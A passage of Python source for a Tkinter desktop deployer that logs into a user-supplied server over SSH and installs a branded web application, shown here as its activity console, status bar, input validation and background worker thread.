        self.logo_name.configure(text="PNG, JPG, SVG, WEBP or ICO", fg=FAINT)
        self.logo_clear.pack_forget()
        self._draw_logo()
        self._draw_logo_preview()

    def _draw_logo_preview(self):
        self.logo_preview.delete("all")
        photo = _load_logo(44, self.brand_logo_path)
        if photo:
            self.logo_preview.create_image(24, 24, image=photo)
            self._preview_ref = photo
        else:
            self.logo_preview.create_text(24, 24, text="🐾", font=(UI, 16), fill=FAINT)

    def _console(self, parent):
        bar = tk.Frame(parent, bg=PANEL)
        bar.pack(fill="x", padx=16, pady=(12, 0))
        tk.Label(bar, text="ACTIVITY", bg=PANEL, fg=MUTED,
                 font=(UI_SB, 8)).pack(side="left")
        self.copy_btn = Button(bar, "Copy", self._copy_log, kind="ghost",
                               height=24, font=(UI, 8), radius=6, width=54)
        self.copy_btn.pack(side="right")

        self.progress = Progress(parent)
        self.progress.pack(fill="x", padx=16, pady=(6, 6))
        self.steps = Steps(parent)
        self.steps.pack(fill="x", padx=16)

        wrap = tk.Frame(parent, bg=PANEL2, highlightthickness=1,
                        highlightbackground=LINE)
        wrap.pack(fill="both", expand=True, padx=16, pady=(6, 14))
        self.logbox = tk.Text(
            wrap, bg=PANEL2, fg="#cfcfd8", insertbackground=ACCENT_HI,
            font=(MONO, 9), relief="flat", bd=0, wrap="word", padx=12, pady=10,
            selectbackground=ACCENT_DIM, selectforeground=TEXT)
        sb = ttk.Scrollbar(wrap, orient="vertical", command=self.logbox.yview)
        sb.pack(side="right", fill="y")
        self.logbox.configure(yscrollcommand=sb.set)
        self.logbox.pack(side="left", fill="both", expand=True)
        for tag, color in (("ok", GREEN), ("warn", AMBER), ("err", RED),
                           ("info", MUTED), ("hi", ACCENT_HI)):
            self.logbox.tag_configure(tag, foreground=color)
        self.logbox.configure(state="disabled")

        self._log(f"[*] Deployer v{BUILD} ready")
        self._log("[*] Choose a platform and fill in the connection details")
        self._log("[*] The domain is optional — leave it blank to add later")
        self._log("[*] Existing installs are backed up before anything is replaced")

    def _statusbar(self):
        bar = tk.Frame(self, bg=BG)
        bar.grid(row=3, column=0, sticky="ew", padx=18, pady=(0, 10))
        tk.Label(bar, text=f"v{BUILD}", bg=BG, fg=FAINT,
                 font=(UI, 8)).pack(side="left")
        self.hint = tk.Label(bar, text="Idle", bg=BG, fg=FAINT, font=(UI, 8))
        self.hint.pack(side="right")

    # ── behaviour ────────────────────────────────────────────────────────────

    def _log(self, msg):
        if msg.startswith("[+]"):
            tag = "ok"
        elif msg.startswith("[!]"):
            tag = "warn"
        elif msg.startswith("[ERROR]"):
            tag = "err"
        elif msg.startswith("    "):
            tag = "info"
        else:
            tag = "hi" if msg.startswith("[*]") else None

        def _append():
            self.logbox.configure(state="normal")
            self.logbox.insert("end", msg + "\n", tag or ())
            self.logbox.see("end")
            self.logbox.configure(state="disabled")
        self.after(0, _append)

    def _copy_log(self):
        text = self.logbox.get("1.0", "end").strip()
        self.clipboard_clear()
        self.clipboard_append(text)
        self.hint.configure(text="Log copied")

    def _toggle_railway(self):
        if self.var_platform.get() == "railway":
            self.var_user.set("admin")
        else:
            self.var_user.set("root")

    def _progress(self, n):
        def go():
            self.progress.set(n)
            self.steps.update_to(n)
        self.after(0, go)

    def start(self):
        if self.busy:
            return
        ip = self.var_ip.get().strip()
        port = self.var_port.get().strip() or "22"
        user = self.var_user.get().strip()
        pw = self.var_pass.get()
        domain = re.sub(r"^https?://", "", self.var_domain.get().strip().lower()).split("/")[0]
        platform = self.var_platform.get()

        if not ip or not user or not pw:
            messagebox.showerror("Missing fields",
                                 "Host, login and password are all required.")
            return
        if domain and "." not in domain:
            messagebox.showerror("Bad domain", f"'{domain}' does not look like a domain.")
            return

        brand = self.var_brand.get().strip() or "CRIMSON PAW"
        theme = self.var_theme.get() or DEFAULT_THEME
        logo = self.brand_logo_path
        self.busy = True
        self.btn.set_state("disabled")
        self.btn.set_text("Deploying…")
        self._set_status("running")
        self.hint.configure(text="Deploying")
        self.progress.set(1)
        self.steps.update_to(0)
        threading.Thread(target=self._worker,
                         args=(ip, port, user, pw, domain, platform, brand, theme, logo),
                         daemon=True).start()

    def _worker(self, ip, port, user, pw, domain, platform, brand, theme, logo):
        ssh = None
        try:
            ssh = SSH(ip, port, user, pw, self._log, platform=platform)
            ssh.connect()
            url = Installer(ssh, domain, self._progress,
                            brand=brand, theme=theme, logo=logo).run()
            self.after(0, lambda: self._set_status("done"))
            self.after(0, lambda: self.hint.configure(text="Complete"))
            if url:
                self._log(f"[*] Opening {url}")
                self.after(0, lambda: webbrowser.open(url, new=2))
        except Exception as e:
            self._log("")
            self._log("[ERROR] " + str(e))
            self._log(traceback.format_exc().splitlines()[-1])
            self.after(0, lambda: self._set_status("failed"))
            self.after(0, lambda: self.hint.configure(text="Failed"))
            self.after(0, lambda: messagebox.showerror("Deploy failed", str(e)[:800]))
        finally:
            if ssh:
                ssh.close()
            self.busy = False
            self.after(0, lambda: self.btn.set_state("normal"))
            self.after(0, lambda: self.btn.set_text("Deploy"))


def main():
    App().mainloop()


if __name__ == "__main__":
    main()
